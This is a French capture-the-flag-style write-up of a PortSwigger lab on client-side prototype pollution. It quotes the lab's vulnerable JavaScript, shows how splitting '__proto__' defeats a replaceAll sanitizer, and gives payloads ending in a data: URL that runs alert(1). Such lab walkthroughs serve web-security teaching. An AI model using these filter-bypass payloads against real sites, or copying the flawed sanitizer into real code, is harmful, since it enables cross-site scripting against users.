---
icon: code-branch
---

# Prototype pollution côté client via sanitisation défectueuse

### Client-side prototype pollution via flawed sanitization

{% embed url="https://portswigger.net/web-security/prototype-pollution/client-side/lab-prototype-pollution-client-side-prototype-pollution-via-flawed-sanitization" %}

#### 1) Contexte et idée générale

L’application lit les paramètres d’URL puis les transforme en objet JavaScript via `deparam(...)` :

* Elle construit `config = { params: deparam(...) }`
* Ensuite, elle utilise `config.transport_url` pour charger un `<script src="...">`

Pour éviter la prototype pollution, les devs ont ajouté `sanitizeKey()` qui supprime les sous-chaînes suivantes dans les clés :\
`constructor`, `__proto__`, `prototype`.

Problème : cette “sanitisation” fait juste un **replaceAll**. Si on **découpe** le mot interdit en morceaux, après remplacement il peut **se reconstituer**.

```javascript
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString())};
    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}

function sanitizeKey(key) {
    let badProperties = ['constructor','__proto__','prototype'];
    for(let badProperty of badProperties) {
        key = key.replaceAll(badProperty, '');
    }
    return key;
}

window.addEventListener("load", searchLogger);
```

#### 2) Source : contourner le filtre et polluer `Object.prototype`

Le filtre enlève `__proto__` si c’est présent tel quel.\
On le reconstruit en mettant `__proto__` **au milieu** d’une clé plus grande, de manière à ce que, après suppression, la clé finale devienne exactement `__proto__`.

Payload (contournement) :

```javascript
?__pro__proto__to__[foo]=bar
```

Après sanitisation :

* `__pro__proto__to__` → (suppression de `__proto__`) → `__proto__`

Donc ça revient à faire :

* `?__proto__[foo]=bar` → pollution du prototype global

Vérification dans la console :

```javascript
console.log({}.foo) 
```

<figure><img src="../../.gitbook/assets/image (120).png" alt="" width="520"><figcaption></figcaption></figure>

#### 4) Exploit final : déclencher `alert()`

On pollue `transport_url` avec un schéma `data:` qui exécute du JS quand le script est chargé :

```javascript
?__pro__proto__to__[transport_url]=data:,alert(1)
```

<figure><img src="../../.gitbook/assets/image (121).png" alt=""><figcaption></figcaption></figure>
